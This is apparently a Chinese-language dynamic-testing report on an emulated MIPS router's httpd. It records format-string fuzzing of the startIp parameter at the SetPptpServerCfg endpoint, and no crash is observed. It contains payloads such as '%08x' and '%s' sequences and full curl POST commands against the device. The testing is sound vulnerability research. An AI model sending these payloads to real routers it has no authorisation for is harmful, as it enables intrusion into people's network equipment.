# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261231c/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 2 · `formSetPPTPServer` → sprintf[fmt]

- 结论：**未打出崩溃**
- 源：websGetVar(startIp) · via `v10` · 端点 `SetPptpServerCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `startIp` = `%08x.%08x.%08x…（40B）` | 未崩溃 |  |
| `startIp` = `%08x.%08x.%08x…（160B）` | 未崩溃 |  |
| `startIp` = `%s%s%s%s%s%s%s…（64B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetPptpServerCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "startIp=%2508x.%2508x.%2508x.%2508x.%2508x.%2508x.%2508x.%2508x."
```

## 链 3 · `formSetPPTPServer` → sprintf[fmt]

- 结论：**未打出崩溃**
- 源：websGetVar(startIp) · via `v11` · 端点 `SetPptpServerCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `startIp` = `%08x.%08x.%08x…（40B）` | 未崩溃 |  |
| `startIp` = `%08x.%08x.%08x…（160B）` | 未崩溃 |  |
| `startIp` = `%s%s%s%s%s%s%s…（64B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetPptpServerCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "startIp=%2508x.%2508x.%2508x.%2508x.%2508x.%2508x.%2508x.%2508x."
```

